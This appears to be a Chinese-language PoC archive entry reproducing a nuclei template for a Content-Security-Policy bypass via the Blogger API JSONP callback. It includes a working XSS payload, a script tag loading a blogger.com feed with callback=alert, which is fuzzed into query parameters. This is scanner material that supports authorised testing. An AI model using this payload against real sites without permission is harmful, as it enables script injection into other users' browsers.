---
title: 'blogger-api-csp-bypass: Content-Security-Policy Bypass - Blogger API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: blogger-api
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/blogger-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/JCjDrcf0WomA3n3586BZ7f4ENqn5ogttmsFBlAoY4-6SRx7v3M0h-jQdWsTGIB78DyOFlozpYfH_Qi17DGnMdaDr_cfPL-PmCw_R_UJ9q1aBtqSOIA
references:
- https://s4e.io/tools/google-apis-blogger-content-security-policy-bypass-scanner
- https://developers.google.com/blogger/docs/3.0/using
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.cobalt.io/blog/csp-and-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
---

# blogger-api-csp-bypass: Content-Security-Policy Bypass - Blogger API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JCjDrcf0WomA3n3586BZ7f4ENqn5ogttmsFBlAoY4-6SRx7v3M0h-jQdWsTGIB78DyOFlozpYfH_Qi17DGnMdaDr_cfPL-PmCw_R_UJ9q1aBtqSOIA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：blogger-api
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: blogger-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Blogger API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,blogger-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "blogger.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: blogger_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://www.blogger.com/feeds/8063678697117239807/posts/default?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "blogger_api_csp_xss == true"
# digest: 4b0a00483046022100dc19fb09e5dced27715b35a3ad1dffa1e10b6a0ee596d5521ccf8290018ba874022100d56bb0952060d255ef1d9a1aef12e9823f17e2a6b28efc94e6f4420c26b371b8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_blogger-api-csp-bypass-content-security-policy-bypass-blogger-api.yaml`](../../pocs/2025/2025_blogger-api-csp-bypass-content-security-policy-bypass-blogger-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/blogger-api-csp-bypass.yaml
- https://s4e.io/tools/google-apis-blogger-content-security-policy-bypass-scanner
- https://developers.google.com/blogger/docs/3.0/using
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.cobalt.io/blog/csp-and-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
